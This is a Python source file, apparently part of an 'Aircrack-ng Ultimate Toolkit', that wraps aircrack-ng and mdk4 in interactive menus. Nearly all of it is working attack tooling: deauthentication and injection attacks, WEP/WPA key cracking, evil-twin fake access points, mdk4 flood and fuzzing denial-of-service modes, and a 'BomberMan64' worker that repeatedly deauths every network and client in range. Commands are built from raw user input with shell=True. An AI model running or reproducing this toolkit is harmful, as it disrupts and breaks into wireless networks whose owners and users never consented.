    current = input(c('yellow', f"  Enter extra args [{EXTRA_ARGS}]: ")).strip()
    global EXTRA_ARGS
    EXTRA_ARGS = current if current else ""
    print(c('green', f"\n  [+] Extra args: '{EXTRA_ARGS}'"))
    time.sleep(1)

# ============================================================================
# COMMAND EXECUTION
# ============================================================================

def run_cmd(cmd, show_cmd=True, wait=True):
    """Run a shell command with live output."""
    full = f"{cmd} {EXTRA_ARGS}".strip()
    if show_cmd:
        print(c('bold', c('blue', f"\n  [+] {full}\n")))
    proc = subprocess.Popen(full, shell=True, stdout=subprocess.PIPE,
                            stderr=subprocess.STDOUT, universal_newlines=True)
    try:
        for line in proc.stdout:
            print(line, end='', flush=True)
            if STOP_EVENT.is_set():
                proc.terminate()
                break
        proc.wait()
    except KeyboardInterrupt:
        proc.terminate()
        print(c('red', "\n[!] Interrupted"))
    if wait:
        get_enter()
    return proc.returncode

def run_bg(cmd):
    """Run a command in the background, return Popen object."""
    full = f"{cmd} {EXTRA_ARGS}".strip()
    print(c('bold', c('blue', f"\n  [+] BG: {full}\n")))
    return subprocess.Popen(full, shell=True, stdout=subprocess.PIPE,
                            stderr=subprocess.PIPE)

# ============================================================================
# AIRMON-NG MENU
# ============================================================================

def menu_airmon():
    while not STOP_EVENT.is_set():
        clear_screen()
        print_header("AIRMON-NG — Monitor Mode")
        print_menu([
            ('1', 'Start monitor mode: airmon-ng start <iface>'),
            ('2', 'Stop monitor mode:  airmon-ng stop <iface>'),
            ('3', 'Check status:      airmon-ng'),
            ('4', 'Kill interfering processes: airmon-ng check kill'),
            ('5', 'Start on specific channel:  airmon-ng start <iface> <chan>'),
            ('Z', 'Set extra arguments'),
            ('R', 'Return to main menu'),
        ], "Select action")
        ch = getch()
        if ch == '1':
            run_cmd(f"airmon-ng start {INTERFACE}")
        elif ch == '2':
            run_cmd(f"airmon-ng stop {INTERFACE}")
        elif ch == '3':
            run_cmd(f"airmon-ng")
        elif ch == '4':
            run_cmd(f"airmon-ng check kill")
        elif ch == '5':
            chan = input(c('yellow', "  Channel: ")).strip()
            run_cmd(f"airmon-ng start {INTERFACE} {chan}")
        elif ch == 'Z':
            set_extra_args()
        elif ch == 'R':
            break

# ============================================================================
# AIRODUMP-NG MENU
# ============================================================================

def menu_airodump():
    while not STOP_EVENT.is_set():
        clear_screen()
        print_header("AIRODUMP-NG — Packet Capture")
        print_menu([
            ('1', 'Scan all networks (standard)'),
            ('2', 'Scan with channel hopping'),
            ('3', 'Target specific BSSID + channel'),
            ('4', 'Scan and write output to file'),
            ('5', 'Scan for WPS (Wash/Beacon)'),
            ('6', 'Scan with IVs only'),
            ('7', 'Scan specific channel range'),
            ('8', 'Scan for hidden SSIDs (PWR filter)'),
            ('Z', 'Set extra arguments'),
            ('R', 'Return to main menu'),
        ], "Select action")
        ch = getch()
        if ch == '1':
            run_cmd(f"airodump-ng {INTERFACE}")
        elif ch == '2':
            run_cmd(f"airodump-ng -c 1-13 {INTERFACE}")
        elif ch == '3':
            bssid = input(c('yellow', "  BSSID: ")).strip()
            chan = input(c('yellow', "  Channel: ")).strip()
            run_cmd(f"airodump-ng -c {chan} --bssid {bssid} {INTERFACE}")
        elif ch == '4':
            prefix = input(c('yellow', "  Output file prefix: ")).strip()
            run_cmd(f"airodump-ng -w {prefix} {INTERFACE}")
        elif ch == '5':
            run_cmd(f"airodump-ng -W {INTERFACE}")
        elif ch == '6':
            run_cmd(f"airodump-ng --ivs {INTERFACE}")
        elif ch == '7':
            r = input(c('yellow', "  Channel range (e.g. 1-6): ")).strip()
            run_cmd(f"airodump-ng -c {r} {INTERFACE}")
        elif ch == '8':
            run_cmd(f"airodump-ng --berlin 60 -t OPN {INTERFACE}")
        elif ch == 'Z':
            set_extra_args()
        elif ch == 'R':
            break

# ============================================================================
# AIREPLAY-NG MENU
# ============================================================================

def menu_aireplay():
    while not STOP_EVENT.is_set():
        clear_screen()
        print_header("AIREPLAY-NG — Packet Injection")
        print_menu([
            ('1', 'Test injection (card test): aireplay-ng -9'),
            ('2', 'Deauth attack:            aireplay-ng -0 <count>'),
            ('3', 'Fake authentication:      aireplay-ng -1'),
            ('4', 'ARP replay attack:        aireplay-ng -3'),
            ('5', 'PTW/TKIP attack:          aireplay-ng -4'),
            ('6', 'Fragmentation attack:     aireplay-ng -5'),
            ('7', 'Cafe-Latte attack:        aireplay-ng -6'),
            ('8', 'Interactive packet replay: aireplay-ng -2'),
            ('9', 'Hirte/Menkö attack:       aireplay-ng -7'),
            ('0', 'Custom Deauth (continuous)'),
            ('Z', 'Set extra arguments'),
            ('R', 'Return to main menu'),
        ], "Select attack")
        ch = getch()
        if ch == '1':
            run_cmd(f"aireplay-ng -9 {INTERFACE}")
        elif ch == '2':
            bssid = input(c('yellow', "  AP BSSID: ")).strip()
            count = input(c('yellow', "  Packets (0=continuous): ")).strip() or "1"
            run_cmd(f"aireplay-ng -0 {count} -a {bssid} {INTERFACE}")
        elif ch == '3':
            bssid = input(c('yellow', "  AP BSSID: ")).strip()
            mac = input(c('yellow', "  Client MAC (optional): ")).strip()
            extra = f"-h {mac}" if mac else ""
            run_cmd(f"aireplay-ng -1 0 -a {bssid} {extra} {INTERFACE}")
        elif ch == '4':
            bssid = input(c('yellow', "  AP BSSID: ")).strip()
            run_cmd(f"aireplay-ng -3 -b {bssid} {INTERFACE}")
        elif ch == '5':
            bssid = input(c('yellow', "  AP BSSID: ")).strip()
            run_cmd(f"aireplay-ng -4 -b {bssid} {INTERFACE}")
        elif ch == '6':
            bssid = input(c('yellow', "  AP BSSID: ")).strip()
            run_cmd(f"aireplay-ng -5 -b {bssid} {INTERFACE}")
        elif ch == '7':
            bssid = input(c('yellow', "  AP BSSID: ")).strip()
            mac = input(c('yellow', "  Client MAC: ")).strip()
            run_cmd(f"aireplay-ng -6 -b {bssid} -h {mac} {INTERFACE}")
        elif ch == '8':
            run_cmd(f"aireplay-ng -2 {INTERFACE}")
        elif ch == '9':
            bssid = input(c('yellow', "  AP BSSID: ")).strip()
            mac = input(c('yellow', "  Client MAC: ")).strip()
            run_cmd(f"aireplay-ng -7 -b {bssid} -h {mac} {INTERFACE}")
        elif ch == '0':
            bssid = input(c('yellow', "  AP BSSID: ")).strip()
            run_cmd(f"aireplay-ng -0 0 -a {bssid} {INTERFACE}")
        elif ch == 'Z':
            set_extra_args()
        elif ch == 'R':
            break

# ============================================================================
# AIRCRACK-NG MENU
# ============================================================================

def menu_aircrack():
    while not STOP_EVENT.is_set():
        clear_screen()
        print_header("AIRCRACK-NG — Key Cracking")
        print_menu([
            ('1', 'WEP attack (PTW method)'),
            ('2', 'WPA/WPA2 handshake crack with wordlist'),
            ('3', 'WPA/WPA2 handshake crack (stdin pipe)'),
            ('4', 'Dictionary + rules attack'),
            ('5', 'Restore session from file'),
            ('6', 'WEP all-IVs attack'),
            ('7', 'WEP (Korek attacks)'),
            ('8', 'WPA2 PMKID hashcat mode (convert)'),
            ('9', 'Crack hidden ESSID from cap'),
            ('Z', 'Set extra arguments'),
            ('R', 'Return to main menu'),
        ], "Select cracking mode")
        ch = getch()
        if ch == '1':
            cap = input(c('yellow', "  Capture file: ")).strip()
            run_cmd(f"aircrack-ng -a 1 {cap}")
        elif ch == '2':
            cap = input(c('yellow', "  Capture file (.cap): ")).strip()
            wl = input(c('yellow', "  Wordlist: ")).strip()
            run_cmd(f"aircrack-ng -w {wl} {cap}")
        elif ch == '3':
            cap = input(c('yellow', "  Capture file: ")).strip()
            print(c('white', "  Provide wordlist via stdin (Ctrl+D to end):"))
            run_cmd(f"aircrack-ng -w - {cap}")
        elif ch == '4':
            cap = input(c('yellow', "  Capture file: ")).strip()
            wl = input(c('yellow', "  Wordlist: ")).strip()
            rule = input(c('yellow', "  Rule file (e.g. best64.rule): ")).strip()
            run_cmd(f"aircrack-ng -w {wl} -r {rule} {cap}")
        elif ch == '5':
            sess = input(c('yellow', "  Session file: ")).strip()
            run_cmd(f"aircrack-ng -R {sess}")
        elif ch == '6':
            cap = input(c('yellow', "  Capture file: ")).strip()
            run_cmd(f"aircrack-ng -a 1 -e \"\" {cap}")
        elif ch == '7':
            cap = input(c('yellow', "  Capture file: ")).strip()
            run_cmd(f"aircrack-ng -1 -a 1 {cap}")
        elif ch == '8':
            cap = input(c('yellow', "  Capture file: ")).strip()
            run_cmd(f"aircrack-ng -J hashout {cap}")
        elif ch == '9':
            cap = input(c('yellow', "  Capture file: ")).strip()
            run_cmd(f"aircrack-ng -a 2 {cap}")
        elif ch == 'Z':
            set_extra_args()
        elif ch == 'R':
            break

# ============================================================================
# AIRBASE-NG MENU
# ============================================================================

def menu_airbase():
    while not STOP_EVENT.is_set():
        clear_screen()
        print_header("AIRBASE-NG — Fake AP & Client Attacks")
        print_menu([
            ('1', 'Fake AP (open)'),
            ('2', 'Fake AP (WEP)'),
            ('3', 'Fake AP (WPA2) with passphrase'),
            ('4', 'Fake AP with capture file (MITM)'),
            ('5', 'Evil Twin (same ESSID as target)'),
            ('6', 'Probe response emulation'),
            ('7', 'Caffe Latte attack (WEP)'),
            ('8', 'WPA/WPA2 handshake capture fake AP'),
            ('Z', 'Set extra arguments'),
            ('R', 'Return to main menu'),
        ], "Select mode")
        ch = getch()
        if ch == '1':
            essid = input(c('yellow', "  ESSID: ")).strip() or "FreeWiFi"
            run_cmd(f"airbase-ng -e \"{essid}\" {INTERFACE}")
        elif ch == '2':
            essid = input(c('yellow', "  ESSID: ")).strip() or "WEP_Net"
            run_cmd(f"airbase-ng -e \"{essid}\" -W 1 {INTERFACE}")
        elif ch == '3':
            essid = input(c('yellow', "  ESSID: ")).strip() or "Secure_Net"
            psk = input(c('yellow', "  Passphrase: ")).strip() or "password123"
            run_cmd(f"airbase-ng -e \"{essid}\" -W 1 -Z 4 {INTERFACE}")
        elif ch == '4':
            essid = input(c('yellow', "  ESSID: ")).strip()
            run_cmd(f"airbase-ng -e \"{essid}\" -c 1 {INTERFACE}")
        elif ch == '5':
            target = input(c('yellow', "  Target ESSID: ")).strip()
            run_cmd(f"airbase-ng -e \"{target}\" -c 1 {INTERFACE}")
        elif ch == '6':
            run_cmd(f"airbase-ng -P {INTERFACE}")
        elif ch == '7':
            essid = input(c('yellow', "  ESSID: ")).strip()
            run_cmd(f"airbase-ng -e \"{essid}\" -W 1 -L {INTERFACE}")
        elif ch == '8':
            essid = input(c('yellow', "  Target ESSID: ")).strip()
            run_cmd(f"airbase-ng -e \"{essid}\" -c 1 -W 1 {INTERFACE}")
        elif ch == 'Z':
            set_extra_args()
        elif ch == 'R':
            break

# ============================================================================
# ADDITIONAL TOOLS MENU
# ============================================================================

def menu_extra_tools():
    while not STOP_EVENT.is_set():
        clear_screen()
        print_header("ADDITIONAL AIRCRACK-NG TOOLS")
        print_menu([
            ('1', 'airdecap-ng: Decrypt capture with known key'),
            ('2', 'airdecloak-ng: Remove WEP Cloaking from capture'),
            ('3', 'airolib-ng: Precompute WPA hashes database'),
            ('4', 'airtun-ng: Create virtual tunnel interface'),
            ('5', 'airserv-ng: Wireless card TCP server'),
            ('6', 'packetforge-ng: Craft custom encrypted packets'),
            ('7', 'airgraph-ng: Generate graph of network data'),
            ('8', 'besside-ng: Automated WEP cracking'),
            ('9', 'airdrop-ng: Rule-based deauthentication'),
            ('0', 'kismet + airodump integration'),
            ('Z', 'Set extra arguments'),
            ('R', 'Return to main menu'),
        ], "Select tool")
        ch = getch()
        if ch == '1':
            cap = input(c('yellow', "  Capture file: ")).strip()
            key = input(c('yellow', "  WEP key (hex) or WPA passphrase: ")).strip()
            essid = input(c('yellow', "  ESSID: ")).strip()
            run_cmd(f"airdecap-ng -e \"{essid}\" -p {key} {cap}")
        elif ch == '2':
            cap = input(c('yellow', "  Capture file: ")).strip()
            run_cmd(f"airdecloak-ng {cap}")
        elif ch == '3':
            db = input(c('yellow', "  Database name: ")).strip()
            run_cmd(f"airolib-ng {db} --help")
        elif ch == '4':
            run_cmd(f"airtun-ng -a -e test {INTERFACE}")
        elif ch == '5':
            port = input(c('yellow', "  Port (default 666): ")).strip() or "666"
            run_cmd(f"airserv-ng -p {port} -d {INTERFACE}")
        elif ch == '6':
            run_cmd(f"packetforge-ng --help")
        elif ch == '7':
            cap = input(c('yellow', "  CSV file from airodump: ")).strip()
            out = input(c('yellow', "  Output .dot filename: ")).strip() or "graph"
            run_cmd(f"airgraph-ng -i {cap} -o {out} -g AP")
        elif ch == '8':
            run_cmd(f"besside-ng {INTERFACE}")
        elif ch == '9':
            bssid = input(c('yellow', "  Target BSSID: ")).strip()
            run_cmd(f"airdrop-ng -b {bssid} {INTERFACE}")
        elif ch == '0':
            prefix = input(c('yellow', "  Output prefix: ")).strip() or "kismet"
            run_cmd(f"airodump-ng -o kismet -w {prefix} {INTERFACE}")
        elif ch == 'Z':
            set_extra_args()
        elif ch == 'R':
            break

# ============================================================================
# MDK4 FUZZING MENU
# ============================================================================

def menu_mdk4():
    while not STOP_EVENT.is_set():
        clear_screen()
        print_header("MDK4 — FUZZING & ATTACK MATRIX")
        print(c('bold', c('red', " ⚠  WARNING: These attacks are aggressive. Use only on authorized networks.")))
        print_menu([
            ('B', 'Beacon Flood      — Flood 1000+ fake APs (scanner crash/driver overflow)'),
            ('A', 'Auth DoS          — Auth frame flood to all APs (AP lockup / client disconnect)'),
            ('D', 'Deauth Flood      — Mass deauth to all clients (full network DoS)'),
            ('P', 'Probe Flood       — Probe request flood (AP CPU exhaustion)'),
            ('M', 'Michael Exploit   — TKIP Michael countermeasure trigger (AP crypto reset)'),
            ('E', 'EAPOL Start Flood — EAPOL session exhaustion (AP session table overflow)'),
            ('W', 'WIDS Confusion    — Cross-connect clients to WDS (IDS/IPS evasion chaos)'),
            ('F', 'Packet Fuzzer     — Random frame mutation (driver crash/firmware bugs)'),
            ('X', 'PoC Testing        — WiFi protocol vuln PoC (device crash/reboot)'),
            ('S', 'Mesh Attack       — 802.11s mesh network disruption'),
            ('1', 'DUPLICATE FLOOD    — Replay identical frames (type-1 fuzz: duplicate overflow)'),
            ('2', 'NEIGHBOR FLOOD     — Fuzz: change SRC+BSSID (type-2: neighbor table flood)'),
            ('3', 'BUFFER OVERFLOW    — Fuzz: truncated frames (type-3: buffer error finder)'),
            ('4', 'SHOTGUN FUZZ       — Random byte overwrite (type-4: exploit bug hunting)'),
            ('5', 'SCRIPT KID ULTRA   — All fuzz types in sequence (type-5: everything)'),
            ('Z', 'Set extra arguments'),
            ('R', 'Return to main menu'),
        ], "FUZZING MODES & EXPECTED RESULTS")
        ch = getch()
        if ch == 'B':
            chan = input(c('yellow', "  Channel (or 'h' for hop): ")).strip() or "1"
            rate = input(c('yellow', "  Speed pps (default 400): ")).strip() or "400"
            run_cmd(f"mdk4 {INTERFACE} b -c {chan} -s {rate}")
        elif ch == 'A':
            rate = input(c('yellow', "  Speed pps (default 250): ")).strip() or "250"
            run_cmd(f"mdk4 {INTERFACE} a -s {rate}")
        elif ch == 'D':
            bssid = input(c('yellow', "  Target BSSID (or empty for all): ")).strip()
            tgt = f"-B {bssid}" if bssid else ""
            rate = input(c('yellow', "  Speed pps (default 400): ")).strip() or "400"
            run_cmd(f"mdk4 {INTERFACE} d {tgt} -s {rate}")
        elif ch == 'P':
            rate = input(c('yellow', "  Speed pps (default 250): ")).strip() or "250"
            run_cmd(f"mdk4 {INTERFACE} p -s {rate}")
        elif ch == 'M':
            bssid = input(c('yellow', "  Target BSSID: ")).strip()
            run_cmd(f"mdk4 {INTERFACE} m -B {bssid}")
        elif ch == 'E':
            bssid = input(c('yellow', "  Target BSSID: ")).strip()
            rate = input(c('yellow', "  Speed pps (default 250): ")).strip() or "250"
            run_cmd(f"mdk4 {INTERFACE} e -B {bssid} -s {rate}")
        elif ch == 'W':
            bssid = input(c('yellow', "  Target BSSID: ")).strip()
            chan = input(c('yellow', "  Channel: ")).strip() or "1"
            run_cmd(f"mdk4 {INTERFACE} w -B {bssid} -c {chan}")
        elif ch == 'F':
            rate = input(c('yellow', "  Speed pps (default 250): ")).strip() or "250"
            src = input(c('yellow', "  Source 'a' (air) 'b' (beacon) or 'd' (duration): ")).strip() or "ab"
            run_cmd(f"mdk4 {INTERFACE} f -s {src} -t {rate}")
        elif ch == 'X':
            bssid = input(c('yellow', "  Target BSSID: ")).strip()
            chan = input(c('yellow', "  Channel: ")).strip() or "1"
            run_cmd(f"mdk4 {INTERFACE} x -B {bssid} -c {chan}")
        elif ch == 'S':
            run_cmd(f"mdk4 {INTERFACE} s")
        elif ch == '1':
            rate = input(c('yellow', "  Speed pps (default 400): ")).strip() or "400"
            run_cmd(f"mdk4 {INTERFACE} f -t {rate} -f 1")
        elif ch == '2':
            rate = input(c('yellow', "  Speed pps (default 400): ")).strip() or "400"
            run_cmd(f"mdk4 {INTERFACE} f -t {rate} -f 2")
        elif ch == '3':
            rate = input(c('yellow', "  Speed pps (default 400): ")).strip() or "400"
            run_cmd(f"mdk4 {INTERFACE} f -t {rate} -f 3")
        elif ch == '4':
            rate = input(c('yellow', "  Speed pps (default 400): ")).strip() or "400"
            run_cmd(f"mdk4 {INTERFACE} f -t {rate} -f 4")
        elif ch == '5':
            rate = input(c('yellow', "  Speed pps (default 400): ")).strip() or "400"
            run_cmd(f"mdk4 {INTERFACE} f -t {rate} -f 5")
        elif ch == 'Z':
            set_extra_args()
        elif ch == 'R':
            break

# ============================================================================
# BOMBERMAN64 — Mass Deauth Engine
# ============================================================================

def bombermann_worker():
    """Background thread: rapidly deauths all discovered APs and stations."""
    global BOMBERMAN_ACTIVE
    BOMBERMAN_ACTIVE.set()
    scanned_aps = {}
    cycle = 0
    
    while BOMBERMAN_ACTIVE.is_set() and not STOP_EVENT.is_set():
        cycle += 1
        clear_screen()
        cols, rows = get_term()
        
        # Header
        print(c('bold', c('bg_red', c('white', f"  ☠  BOMBERMAN64 - MASS DEAUTH ENGINE  ☠  "))))
        print(c('red', f"  Interface: {INTERFACE} | Cycle: {cycle} | Extra: {EXTRA_ARGS or 'None'}"))
        print(c('yellow', f"  APs targeted: {len(scanned_aps)}"))
        print(c('cyan', f"  {'=' * min(cols, 60)}"))
        print(c('bold', c('white', "  Press 'Q' to stop BomberMan64\n")))
        
        # Scan for APs using airodump (quick 3-second scan)
        scan_cmd = f"airodump-ng {INTERFACE} --output-format csv -w /tmp/bomber_scan 2>/dev/null &"
        scan_pid = subprocess.Popen(scan_cmd, shell=True)
        time.sleep(3)
        scan_pid.terminate()
        
        # Parse the CSV to extract BSSIDs
        aps = {}
        stations = []
        csv_path = "/tmp/bomber_scan-01.csv"
        try:
            with open(csv_path, 'r') as f:
                lines = f.readlines()
            in_aps = True
            for line in lines:
                line = line.strip()
                if "Station MAC" in line or "BSSID" in line:
                    continue
                if "Station" in line and "," not in line.split(",")[0].strip():
                    in_aps = False
                    continue
                if not line or line.startswith("Channel"):
                    continue
                parts = [p.strip() for p in line.split(",")]
                if in_aps and len(parts) >= 6:
                    bssid = parts[0].strip()
                    if len(bssid.split(':')) == 6:
                        power = parts[3].strip()
                        channel = parts[5].strip()
                        essid = parts[13].strip() if len(parts) > 13 else ""
                        aps[bssid] = {'ch': channel, 'essid': essid, 'pwr': power}
                elif not in_aps and len(parts) >= 6:
                    mac = parts[0].strip()
                    if len(mac.split(':')) == 6:
                        stations.append(mac)
            scanned_aps = aps
        except:
            pass
        
        # Deauth ALL APs
        deauth_count = 0
        for bssid, info in list(aps.items())[:50]:  # Cap at 50 APs per cycle
            if not BOMBERMAN_ACTIVE.is_set():
                break
            chan = info.get('ch', '1')
            essid = info.get('essid', '?')[:15]
            # Fire deauths to AP broadcast and to each station
            cmd1 = f"aireplay-ng -0 1 -a {bssid} {INTERFACE} {EXTRA_ARGS} 2>/dev/null"
            subprocess.Popen(cmd1, shell=True)
            deauth_count += 1
            
            # Also per-station deauth
            for sta in stations[:10]:
                cmd2 = f"aireplay-ng -0 1 -a {bssid} -c {sta} {INTERFACE} {EXTRA_ARGS} 2>/dev/null"
                subprocess.Popen(cmd2, shell=True)
                deauth_count += 1
        
        # Also fire mdk4 deauth for maximum carnage
        mdk_cmd = f"mdk4 {INTERFACE} d -s 500 {EXTRA_ARGS} 2>/dev/null &"
        subprocess.Popen(mdk_cmd, shell=True)
        
        print(c('green', f"  [✓] Cycle {cycle}: {deauth_count} deauth packets fired"))
        print(c('dim', c('white', f"  [i] APs found: {len(aps)}, Stations: {len(stations)}")))
        
        time.sleep(2)  # Brief pause before next scan cycle

def bombermann_menu():
    """Run BomberMan64 mass deauth."""
    global BOMBERMAN_THREAD, BOMBERMAN_ACTIVE
    
    if BOMBERMAN_ACTIVE.is_set():
        print(c('yellow', "  BomberMan64 is already running. Stop it first."))
        get_enter()
        return
    
    clear_screen()
    print_header("☠  BOMBERMAN64 - MASS DEAUTH INITIALIZATION  ☠")
    print(c('red', c('bold', "  ⚠  THIS WILL DEAUTH ALL NETWORKS IN RANGE AGGRESSIVELY")))
    print(c('white', "  - Scans all APs every 3 seconds"))
    print(c('white', "  - Fires deauth to AP broadcast and all connected stations"))
    print(c('white', "  - Also runs mdk4 deauth flood in parallel"))
    print(c('white', "  - Prioritizes APs over stations"))
    print(c('white', "  - Press Q in the bomber screen to stop\n"))
    
    ch = input(c('yellow', "  Start BomberMan64? (y/N): ")).strip().upper()
    if ch != 'Y':
        return
    
    BOMBERMAN_ACTIVE.clear()
    BOMBERMAN_THREAD = threading.Thread(target=bombermann_worker, daemon=True)
    BOMBERMAN_THREAD.start()
    
    # Wait for quit signal
    print(c('green', "  [+] BomberMan64 is running! Press 'q' to stop."))
    while BOMBERMAN_ACTIVE.is_set() and not STOP_EVENT.is_set():
        try:
            ch = sys.stdin.read(1).lower()
            if ch == 'q':
                break
        except:
            time.sleep(0.1)
    
    BOMBERMAN_ACTIVE.clear()
    # Kill background processes
    subprocess.run("pkill -f aireplay-ng; pkill -f mdk4; pkill -f airodump-ng", 
                   shell=True, stderr=subprocess.DEVNULL)
    print(c('red', "\n  [!] BomberMan64 stopped."))
    get_enter()

# ============================================================================
# MAIN MENU
# ============================================================================

def main_menu():
    """Primary navigation loop."""
    while not STOP_EVENT.is_set():
        clear_screen()
        
        # Random 3D psychedelic animated theme
        logo = random.choice(ALL_THEMES)
        animate_logo(logo, duration=3.0)
        
        # Brief static burst between logo and menu
        static_animation(duration=0.8, intensity=0.25)
        
        cols, _ = get_term()
        print(c('cyan', '=' * cols))
        print(c('bold', c('bg_magenta', c('white', f"  AIRCRACK-NG ULTIMATE TOOLKIT v3.0  "))))
        print(c('cyan', '=' * cols))
        print(c('dim', c('white', f"  {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} | Interface: {INTERFACE}")))
        print(c('cyan', '=' * cols))
        
        print_menu([
            ('1', 'airmon-ng      — Monitor mode control'),
            ('2', 'airodump-ng    — Packet capture & network scanning'),
            ('3', 'aireplay-ng    — Packet injection & attacks'),
            ('4', 'aircrack-ng    — WEP/WPA key cracking'),
            ('5', 'airbase-ng     — Fake AP & evil twin attacks'),
            ('6', 'MDK4 Fuzzing   — Fuzzing & advanced DoS attacks'),
            ('7', 'Extra Tools    — airdecap, airtun, besside, etc.'),
            ('B', 'BomberMan64    — ☠ MASS DEAUTH: ALL APs + STATIONS'),
            ('I', 'Set interface'),
            ('Z', 'Set extra arguments (appended to all commands)'),
            ('Q', 'Quit'),
        ], "MAIN MENU")
        
        print(c('dim', c('white', "  Press key and Enter (or just key in raw mode)...\n")))
        
        ch = getch()
        if ch == '1':
            menu_airmon()
        elif ch == '2':
            menu_airodump()
        elif ch == '3':
            menu_aireplay()
        elif ch == '4':
            menu_aircrack()
        elif ch == '5':
            menu_airbase()
        elif ch == '6':
            menu_mdk4()
        elif ch == '7':
            menu_extra_tools()
        elif ch == 'B':
            bombermann_menu()
        elif ch == 'I':
            set_interface()
        elif ch == 'Z':
            set_extra_args()
        elif ch == 'Q':
            print(c('red', "\n  [!] Exiting..."))
            BOMBERMAN_ACTIVE.clear()
            subprocess.run("pkill -f aireplay-ng; pkill -f mdk4; pkill -f airodump-ng 2>/dev/null", 
                           shell=True)
            STOP_EVENT.set()
            break

# ============================================================================
# SIGNAL HANDLER
# ============================================================================

def signal_handler(sig, frame):
    print(c('red', "\n\n  [!] Caught interrupt. Cleaning up..."))
    BOMBERMAN_ACTIVE.clear()
    subprocess.run("pkill -f aireplay-ng; pkill -f mdk4; pkill -f airodump-ng 2>/dev/null", shell=True)
    sys.exit(0)

# ============================================================================
# ENTRY POINT
# ============================================================================

if __name__ == "__main__":
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)
    
    # Check if running as root
    if os.geteuid() != 0:
        print(c('red', "  [!] This script requires root privileges."))
        print(c('yellow', "  Run with: sudo python3 aircrack_toolkit.py"))
        sys.exit(1)
    
    # Initial static animation splash
    clear_screen()
    static_animation(duration=1.5, intensity=0.35)
    time.sleep(0.3)
    
    try:
        main_menu()
    except KeyboardInterrupt:
        pass
    finally:
        print(c('reset', ''))
        BOMBERMAN_ACTIVE.clear()
        subprocess.run("pkill -f aireplay-ng; pkill -f mdk4; pkill -f airodump-ng 2>/dev/null", shell=True)
        print(c('green', "\n  [+] Clean exit. Happy hacking.\n"))